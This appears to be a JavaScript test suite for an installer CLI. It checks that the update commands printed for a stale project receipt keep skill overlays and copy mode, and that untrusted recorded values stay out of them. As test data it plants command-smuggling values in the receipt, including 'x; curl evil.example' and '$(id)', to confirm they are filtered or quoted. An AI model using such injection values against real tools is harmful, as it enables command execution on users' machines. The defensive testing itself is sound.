'use strict';

// Issue #2383: the update commands dhpk prints for a project-sync surface keep
// the requested and the installed skill overlays.

const fs = require('node:fs');
const path = require('node:path');
const { test, run, assert } = require('./_lib/tinytest');
const { setup, runLifecycle } = require('./_lib/dhpk-install-update-fixtures');
const { staleReceiptCommand } = require('../scripts/lib/plan-boundary-envelope');

const OVERLAY = 'harness-setup';
const HOSTILE = 'x; curl evil.example';

function receiptFile(env) {
  return path.join(env.project, '.cursor', '.dhpk-installed.json');
}

function editReceipt(env, change) {
  const receipt = JSON.parse(fs.readFileSync(receiptFile(env), 'utf8'));
  fs.writeFileSync(receiptFile(env), `${JSON.stringify({ ...receipt, ...change(receipt) }, null, 2)}\n`);
}

function installCursor(env, args = []) {
  const report = runLifecycle(env, ['cursor', 'install', '--yes', ...args]);
  assert.strictEqual(report.exitCode, 0, JSON.stringify(report.diagnostics));
}

function overlayInstalled(env) {
  return fs.existsSync(path.join(env.project, '.cursor', 'skills', OVERLAY, 'SKILL.md'))
    && fs.existsSync(path.join(env.project, '.cursor', 'agents', 'harness-reviser.md'));
}

function printedCommand(report) {
  const entry = report.remediation.find((item) => item.kind === 'update');
  assert.ok(entry && entry.command, JSON.stringify(report.remediation));
  return entry;
}

// The fixture appends --project-root and --json itself, and its path needs no quoting.
function runPrinted(env, command) {
  const words = command.split(' ');
  assert.strictEqual(words[0], 'dhpk-install', command);
  const root = words.indexOf('--project-root');
  assert.strictEqual(words[root + 1], env.project, command);
  return runLifecycle(env, [...words.slice(1, root), ...words.slice(root + 2), '--yes']);
}

function blockedUpdate(env, args = []) {
  const report = runLifecycle(env, ['cursor', 'update', '--yes', ...args]);
  assert.strictEqual(report.exitCode, 2, JSON.stringify(report.reasonCodes));
  assert.deepStrictEqual(report.reasonCodes, ['STALE_RECEIPT']);
  return report;
}

test('testStaleReceiptCommand_InstalledOverlay_KeepsTheSkill', () => {
  const env = setup('skill-keep');
  installCursor(env, ['--skill', OVERLAY]);
  assert.ok(overlayInstalled(env));

  const report = blockedUpdate(env);
  const entry = printedCommand(report);
  assert.match(entry.command, /--skill harness-setup\b/);
  assert.match(entry.summary, /Omit .*--skill/);
  assert.ok(report.installer.stderr.some((line) => /ACTION REQUIRED: .*--migrate .*--skill harness-setup/.test(line)),
    report.installer.stderr.join('\n'));

  const applied = runPrinted(env, entry.command);
  assert.strictEqual(applied.exitCode, 0, JSON.stringify(applied.diagnostics));
  assert.ok(overlayInstalled(env));
});

test('testStaleReceiptCommand_RequestedOverlay_InstallsTheSkill', () => {
  const env = setup('skill-add');
  installCursor(env);
  assert.ok(!overlayInstalled(env));

  const applied = runPrinted(env, printedCommand(blockedUpdate(env, ['--skill', OVERLAY])).command);

  assert.strictEqual(applied.exitCode, 0, JSON.stringify(applied.diagnostics));
  assert.ok(overlayInstalled(env));
});

test('testStaleReceiptCommand_UntrustedRecordedIds_AreNotPrinted', () => {
  const env = setup('skill-untrusted');
  installCursor(env, ['--skill', OVERLAY]);
  editReceipt(env, (receipt) => ({
    selectedStableIds: [...receipt.selectedStableIds, HOSTILE, 'no-such-skill', 7, null],
  }));

  const report = blockedUpdate(env);
  const entry = printedCommand(report);

  assert.match(entry.command, /--migrate --skill harness-setup --project-root/);
  const printed = `${JSON.stringify(report.remediation)}\n${report.installer.stderr.join('\n')}`;
  assert.ok(!/evil|no-such-skill/.test(printed), printed);
});

test('testStaleReceiptCommand_CommonSelection_HasNoSkillFlag', () => {
  const env = setup('skill-common');
  installCursor(env);
  editReceipt(env, () => ({ selectionFingerprint: 'changed' }));

  const entry = printedCommand(blockedUpdate(env));

  assert.strictEqual(entry.command, `dhpk-install cursor update --migrate --project-root ${env.project}`);
});

test('testStaleReceiptCommand_NonListRecordedSelection_IsIgnored', () => {
  const env = setup('skill-invalid');
  installCursor(env);
  editReceipt(env, () => ({ selectionFingerprint: 'changed', selectedStableIds: { evil: true } }));

  assert.ok(!printedCommand(blockedUpdate(env)).command.includes('--skill'));
});

test('testStaleReceiptCommand_SkillIds_AreShellQuoted', () => {
  assert.strictEqual(
    staleReceiptCommand({ surface: 'cursor', projectRoot: '/tmp/project', skillIds: ['a', '$(id)'] }),
    "dhpk-install cursor update --migrate --skill a --skill '$(id)' --project-root /tmp/project",
  );
});

test('testStatusRemediation_StaleSurfaceWithOverlay_KeepsTheSkill', () => {
  const env = setup('skill-status');
  installCursor(env, ['--skill', OVERLAY]);
  editReceipt(env, () => ({ plugin_version: '0.0.1' }));

  const status = runLifecycle(env, ['cursor', 'status', '--offline']);
  const diagnostic = status.surfaces.cursor.diagnostics.find((item) => item.code === 'SURFACE_STALE');
  assert.ok(diagnostic, JSON.stringify(status.surfaces.cursor.diagnostics));
  const entry = printedCommand(diagnostic);
  assert.match(entry.command, /--skill harness-setup\b/);
  assert.match(entry.summary, /Omit .*--skill/);

  const applied = runPrinted(env, entry.command);
  assert.strictEqual(applied.exitCode, 0, JSON.stringify(applied.diagnostics));
  assert.ok(overlayInstalled(env));
});

function assertCopyInstall(env) {
  assert.strictEqual(JSON.parse(fs.readFileSync(receiptFile(env), 'utf8')).mode, 'copy');
  assert.ok(fs.lstatSync(path.join(env.project, '.cursor', 'agents', 'code-reviewer.md')).isFile());
}

test('testStaleReceiptCommand_CopyInstall_KeepsTheCopyMode', () => {
  const env = setup('mode-stale');
  installCursor(env, ['--mode', 'copy']);
  assertCopyInstall(env);
  editReceipt(env, () => ({ selectionFingerprint: 'changed' }));

  const report = blockedUpdate(env);
  const { command } = printedCommand(report);
  assert.strictEqual(command, `dhpk-install cursor update --migrate --mode copy --project-root ${env.project}`);
  assert.ok(report.installer.stderr.some((line) => /ACTION REQUIRED: bash \S+ --copy --migrate/.test(line)),
    report.installer.stderr.join('\n'));
  const symlink = blockedUpdate(env, ['--mode', 'symlink']);
  assert.ok(!printedCommand(symlink).command.includes('--mode'));
  assert.ok(!symlink.installer.stderr.join('\n').includes('--copy'));

  const applied = runPrinted(env, command);
  assert.strictEqual(applied.exitCode, 0, JSON.stringify(applied.diagnostics));
  assertCopyInstall(env);
});

test('testStaleReceiptCommand_UntrustedRecordedMode_AddsNoFlag', () => {
  const env = setup('mode-untrusted');
  installCursor(env);
  editReceipt(env, () => ({ selectionFingerprint: 'changed', mode: `copy; ${HOSTILE}` }));

  const report = blockedUpdate(env);
  assert.strictEqual(printedCommand(report).command, `dhpk-install cursor update --migrate --project-root ${env.project}`);
  assert.ok(!report.installer.stderr.join('\n').includes('--copy'));
});

test('testStatusRemediation_StaleCopyInstall_KeepsTheCopyMode', () => {
  const env = setup('mode-status');
  installCursor(env, ['--mode', 'copy']);
  editReceipt(env, () => ({ plugin_version: '0.0.1' }));

  const status = runLifecycle(env, ['cursor', 'status', '--offline']);
  const diagnostic = status.surfaces.cursor.diagnostics.find((item) => item.code === 'SURFACE_STALE');
  const { command } = printedCommand(diagnostic);
  assert.match(command, / --mode copy /);
  assert.strictEqual(runPrinted(env, command).exitCode, 0);
  assertCopyInstall(env);
});

run('dhpk-install-skill-remediation');
